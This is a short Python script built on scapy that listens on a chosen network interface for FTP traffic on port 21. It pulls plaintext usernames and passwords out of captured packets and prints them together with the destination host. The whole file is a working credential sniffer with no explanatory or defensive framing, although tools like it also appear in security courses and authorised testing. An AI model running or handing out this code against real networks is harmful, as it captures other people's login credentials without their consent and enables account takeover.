#!/usr/bin/python

import optparse
from scapy.all import *

def ftp_sniffer(packet):
    dest = packet.getlayer(IP).dst
    raw = packet.sprintf("%Raw.load%")
    user = re.findall('(?i)USER (.*)', raw)
    password = re.findall('(?i)PASS (.*)', raw)
    if user:
        print("[*] Detected FTP Login to: " + str(dest))
        print("[+] User account: " + str(user[0]).strip('\r').strip('\n'))
    elif password:
        print("[+] Password: " + str(password[0]).strip('\r').strip('\n'))

def main():
    parser = optparse.OptionParser("usage: %prog -i <interface>")
    parser.add_option("-i", dest="interface", type="string", help="Interface to sniff on")

    (options, args) = parser.parse_args()
    if options.interface is None:
        print(parser.usage)
        exit(0)
    else:
        conf.iface = options.interface

    try:
        sniff(filter="tcp port 21", prn=ftp_sniffer)

    except KeyboardInterrupt:
        print("\n[+] Exiting...")
        exit(0)

main()